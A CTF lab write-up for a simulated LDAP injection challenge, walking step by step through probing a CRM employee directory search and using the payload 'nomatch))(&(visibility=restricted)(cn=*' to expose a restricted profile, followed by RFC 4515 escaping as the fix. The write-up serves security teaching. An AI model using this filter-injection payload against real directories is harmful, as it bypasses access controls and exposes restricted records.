# Stage 5 — Employee Directory
## Simulated LDAP Injection — CTF Solution Walkthrough

- **Challenge Name:** Employee Directory (Stage 5)
- **Challenge Category:** Web Application Security — Simulated LDAP Injection
- **Participant Role:** `CTF_PARTICIPANT`
- **Application Module:** Employee Directory
- **Difficulty:** Medium

---

## Table of Contents

- [Challenge Overview](#challenge-overview)
- [Prerequisites](#prerequisites)
- [Step-by-Step Solution](#step-by-step-solution)
  - [Step 1 — Sign In to the CRM Application](#step-1--sign-in-to-the-crm-application)
  - [Step 2 — Open the Employee Directory](#step-2--open-the-employee-directory)
  - [Step 3 — Baseline Normal Employee Search](#step-3--baseline-normal-employee-search)
  - [Step 4 — Search for Restricted Profile Ordinarily](#step-4--search-for-restricted-profile-ordinarily)
  - [Step 5 — Probe LDAP Filter Syntax](#step-5--probe-ldap-filter-syntax)
  - [Step 6 — Network Request Inspection](#step-6--network-request-inspection)
  - [Step 7 — Exploratory Response Analysis](#step-7--exploratory-response-analysis)
  - [Step 8 — Bypass Visibility Filter via LDAP Injection](#step-8--bypass-visibility-filter-via-ldap-injection)
  - [Step 9 — Server-Side Completion Verification](#step-9--server-side-completion-verification)
  - [Step 10 — Investigation Notes & All-Stages Completion](#step-10--investigation-notes--all-stages-completion)
- [Testing History Summary](#testing-history-summary)
- [Intended Vulnerability & Safety Boundaries](#intended-vulnerability--safety-boundaries)
- [Restricted Employee Discovery](#restricted-employee-discovery)
- [Stage Completion Verification](#stage-completion-verification)
- [Impact & Mitigation](#impact--mitigation)
- [Final Checklist](#final-checklist)

---

## Challenge Overview

The Stage 4 clue states: *"The restricted audit operation points toward the restricted Security department profile in Employee Directory."*

In **Employee Directory** (`/directory`), users view public staff profiles (`visibility: public`) and search by name or email. Restricted profiles (`visibility: restricted`) are excluded from ordinary listings and searches.

**Objective:**
1. Probe how the directory search constructs its LDAP-like filter expression.
2. Craft a balanced filter-injection payload to query `visibility=restricted`.
3. Discover the restricted Security department profile (`EMP-999`) and confirm all five stages are completed. *(Per documentation security rules, the global flag value itself is redacted.)*

---

## Prerequisites

- **Application URL:** `http://127.0.0.1:5174/`
- **Account:** `participant_a@example.com` (with Stages 1–4 completed so Stage 5 is unlocked).
- **Navigation:** Click **Employee Directory** in the left sidebar (`/directory`).
- **Permitted Tools:** Web browser and **Developer Tools** (`F12` → **Network** → **Fetch/XHR**).

---

## Step-by-Step Solution

### Step 1 — Sign In to the CRM Application

**Objective:** Authenticate as `CTF_PARTICIPANT` (`participant_a@example.com`).

**Action:** Open `http://127.0.0.1:5174/login`, enter credentials, and click **Sign In**.

**Input:**
```text
Work Email: participant_a@example.com
Password:   [REDACTED]
```

**Expected observation:** Redirects to `/customers`.

**Actual result:** Signed in and redirected to `/customers`.

**Explanation:** Establishes the authenticated session.

**Screenshot:**

![CRM Login Page](screenshots/01_login.png)

*Figure 1: CRM Login form with participant email entered and password masked.*

**Conclusion:** Completed. Proceeding to **Employee Directory**.

---

### Step 2 — Open the Employee Directory

**Objective:** Observe the initial public directory listing.

**Action:** Click **Employee Directory** in the left sidebar (`/directory`).

**Input:** None (initial load).

**Expected observation:** Lists only public employee profiles (`EMP-101` through `EMP-105`).

**Actual result:** Displayed `5` public profiles (`Elena Rostova`, `Marcus Vance`, `Jordan Hayes`, `Priya Nair`, `David Kim`). No `Security` department or `restricted` profile appears.

**Explanation:** Ordinary listing enforces `visibility == "public"`.

**Screenshot:**

![Employee Directory Initial View](screenshots/02_employee_directory.png)

*Figure 2: Employee Directory showing 5 public profiles.*

**Conclusion:** Completed. Testing normal search next.

---

### Step 3 — Baseline Normal Employee Search

**Objective:** Verify normal search behavior with a public employee name.

**Action:** Enter `Elena` in the search input and click **Search**.

**Input:**
```text
Elena
```

**Expected observation:** Returns `Elena Rostova` (`EMP-101`, `public`).

**Actual result:** Returned `1` result (`EMP-101`, `Elena Rostova`, `HTTP 200`).

**Explanation:** Normal searches match `cn` or `mail` within `visibility=public` records.

**Screenshot:**

![Normal Directory Search](screenshots/03_normal_search.png)

*Figure 3: Searching `Elena` returns 1 public profile.*

**Conclusion:** Completed. Testing a restricted-profile search next.

---

### Step 4 — Search for Restricted Profile Ordinarily

**Objective:** Verify whether an ordinary name search can return the restricted profile.

**Action:** Enter `Soren` in the search input and click **Search**.

**Input:**
```text
Soren
```

**Expected observation:** Returns `0` matching employees.

**Actual result:** Returned `0` matching employees (`HTTP 200`, `restricted_record_discovered: false`).

**Explanation:** Confirms an active `visibility=public` filter blocks restricted records under normal input.

**Screenshot:**

![Filter Exploration](screenshots/04_filter_exploration.png)

*Figure 4: Searching `Soren` returns 0 records.*

**Conclusion:** Completed. Probing LDAP filter syntax next.

---

### Step 5 — Probe LDAP Filter Syntax

**Objective:** Test whether unescaped LDAP metacharacters such as `)` alter the filter structure.

**Action:** Enter `)` in the search input and click **Search**.

**Input:**
```text
)
```

**Expected observation:** If user input is interpolated unescaped into an LDAP filter string, an unbalanced parenthesis will trigger a filter syntax error.

**Actual result:** Returned `HTTP 400` with alert: `Malformed LDAP filter: invalid compound group.`

**Explanation:** Confirms the search string is interpolated directly into a parenthesized LDAP filter without RFC 4515 escaping (`\28`, `\29`, `\2a`).

**Screenshot:**

![LDAP Syntax Probe](screenshots/05_injection_testing.png)

*Figure 5: Entering `)` triggers `Malformed LDAP filter: invalid compound group.`*

**Conclusion:** Completed. Proceeding to inspect Network request/response and craft a balanced LDAP injection payload.

---

### Step 6 — Network Request Inspection

**Objective:** Inspect the `GET /api/directory/search` request in Chrome DevTools.

**Action:** Open **Developer Tools** (`F12`) → **Network** → **Fetch/XHR** and inspect the search request.

**Input:**
```text
nomatch))(&(visibility=restricted)(cn=*
```

**Expected observation:** `GET /api/directory/search?q=...` returns `200 OK`.

**Actual result:** Observed `GET /api/directory/search` returning `200 OK`. *(Authentication headers omitted for security.)*

**Screenshot:**

![Network Request](screenshots/06_network_request.png)

*Figure 6: Redacted Network view showing `GET /api/directory/search` and `200 OK`.*

**Conclusion:** Completed.

---

### Step 7 — Exploratory Response Analysis

**Objective:** Confirm that ordinary `200 OK` searches (`Soren`) return `restricted_record_discovered: false`.

**Action:** Inspect the JSON **Response** for `q=Soren`.

**Actual result:**
- `total`: `0`
- `restricted_record_discovered`: `false`
- `results`: `[]`

**Screenshot:**

![Exploratory Network Response](screenshots/07_network_response.png)

*Figure 7: JSON response for `q=Soren` showing `total: 0` and `restricted_record_discovered: false`.*

**Conclusion:** Completed.

---

### Step 8 — Bypass Visibility Filter via LDAP Injection

**Objective:** Close the `(cn=*...*)` and `(&(visibility=public)(cn=*...*))` branches, then inject `(&(visibility=restricted)(cn=*` so the outer `(|...)` filter balances cleanly and matches restricted records.

**Action:** Enter `nomatch))(&(visibility=restricted)(cn=*` in the search input and click **Search**.

**Input:**
```text
nomatch))(&(visibility=restricted)(cn=*
```

**Expected observation:** Returns the restricted Security department profile (`EMP-999`).

**Actual result:** Returned `1` restricted profile:
- **Employee ID:** `EMP-999`
- **Common Name:** `Soren Lindholm (Internal Security)`
- **Department:** `Security`
- **Title:** `Principal Security Auditor`
- **Visibility:** `restricted`
- **Notes:** `Restricted directory profile. Global Flag: FLAG{[REDACTED]}`

*(Per security rules, the global flag value is redacted in both the screenshot and this writeup.)*

**Screenshot:**

![Restricted Employee Discovery](screenshots/08_restricted_employee_discovery.png)

*Figure 8: Employee Directory exposing `EMP-999` (`Soren Lindholm`, `Security`, `restricted`) with the global flag redacted.*

**Conclusion:** Completed. Restricted Security department profile discovered.

---

### Step 9 — Server-Side Completion Verification

**Objective:** Confirm via the JSON response that the backend verified Stage 5 completion.

**Action:** Inspect the `GET /api/directory/search` JSON response (with the global flag redacted).

**Actual result:**
- `status`: `200 OK`
- `total`: `1`
- `restricted_record_discovered`: `true`
- `results[0].employee_id`: `"EMP-999"`
- `results[0].visibility`: `"restricted"`

**Explanation:** The backend verified that a `restricted` record was returned, the parsed LDAP AST was structurally altered beyond the default `visibility=public` tree, and the RFC 4515-escaped secure search returns `0` restricted records.

**Screenshot:**

![Stage 5 Completion JSON](screenshots/09_stage_completion.png)

*Figure 9: Verified `/api/directory/search` JSON response showing `restricted_record_discovered: true` (flag redacted).*

**Conclusion:** Completed.

---

### Step 10 — Investigation Notes & All-Stages Completion

**Objective:** Verify in **Investigation Notes** (`/challenges`) that all five stages are marked completed.

**Action:** Click **Investigation Notes** in the sidebar (`/challenges`).

**Actual result:** All five stages (`Stage 1` through `Stage 5`) are marked **Completed** (`Completed: 5 / 5`), and the final global flag submission section is now unlocked. *(Per Stage 5 documentation rules, the global flag was not retrieved, displayed, or submitted here.)*

**Screenshot:**

![All 5 Stages Completed](screenshots/10_investigation_notes.png)

*Figure 10: Stage 5 marked Completed (`5 / 5`) on `/challenges`.*

**Conclusion:** Completed. All five CTF stages verified complete.

---

## Testing History Summary

| # | `q` Input | HTTP Status | `total` | `restricted_record_discovered` | Observed Outcome |
| :- | :--- | :--- | :--- | :--- | :--- |
| 1 | `Elena` | `200` | `1` | `false` | Returned public employee `EMP-101` |
| 2 | `Soren` | `200` | `0` | `false` | Blocked by `visibility=public` filter |
| 3 | `)` | `400` | — | — | `Malformed LDAP filter: invalid compound group.` |
| 4 | `nomatch))(&(visibility=restricted)(cn=*` | `200` | `1` | `true` | Returned restricted `EMP-999` (`Security`) |

---

## Intended Vulnerability & Safety Boundaries

- **Simulated LDAP engine:** This challenge uses an in-memory, custom Python LDAP filter parser (`_parse_ldap_filter`, `_evaluate_ldap_filter`) over fictional employee records. **No real LDAP server, `ldap3` client, or external directory is queried.**
- **Why injection works:** Interpolating unescaped `q` into `(|(&(visibility=public)(cn=*{q}*))(&(visibility=public)(mail=*{q}*)))` lets `))` close the `public` branch and inject `(&(visibility=restricted)(cn=*`.

---

## Restricted Employee Discovery

- **Successful Payload:** `nomatch))(&(visibility=restricted)(cn=*`
- **Discovered Profile:** `EMP-999` — `Soren Lindholm (Internal Security)`, Department: `Security`, Title: `Principal Security Auditor`, Visibility: `restricted` (global flag redacted).

---

## Stage Completion Verification

Confirmed via `restricted_record_discovered: true` in `GET /api/directory/search` and `Completed: 5 / 5` on `/challenges`.

---

## Impact & Mitigation

- **Impact:** Unescaped LDAP filter construction allows attackers to alter boolean logic and bypass directory visibility or access filters.
- **Mitigation:** Escape LDAP metacharacters per RFC 4515 (`\`, `*`, `(`, `)`, `\x00` → `\5c`, `\2a`, `\28`, `\29`, `\00`) before building filter strings and enforce visibility constraints server-side.

---

## Final Checklist

- [x] **Completed:** Signed in as `participant_a@example.com` and opened **Employee Directory**.
- [x] **Completed:** Tested normal search (`Elena`), restricted search (`Soren`), and syntax probe (`)`).
- [x] **Verified Successful:** `nomatch))(&(visibility=restricted)(cn=*` exposed `EMP-999` (`Security`, `restricted`) with `restricted_record_discovered: true`.
- [x] **Verified Successful:** All five stages (`5 / 5`) marked **Completed** on `/challenges`.
- [x] **Verified Successful:** Global flag, passwords, cookies, and JWT tokens completely excluded/redacted from all 10 screenshots and Markdown text.
